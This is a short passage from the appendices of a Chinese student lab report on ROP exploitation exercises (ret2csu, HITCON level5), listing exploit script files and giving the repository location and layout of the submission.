| `2A/exploit/*.py` | 六个课堂案例的 exp |
| `2A/exploit/level5_ret2csu.py` | 扩展题 ret2csu exp |
| `2A/medium-rop/hitcon-level5/` | level5 二进制、源码、libc |

# 附录 C　Git 提交与仓库说明

完整源码、利用脚本、日志与报告均提交在：

```text
https://github.com/joigy/lab2a.git
```

仓库按 `2A/`、`2B/` 分目录组织，提交记录包含靶机编写、编译、利用脚本调试、截图生成等过程。实验提交包中的 `潘政跃_292628015059014_ex2A_src` 目录即为该仓库的 `2A/` 部分。

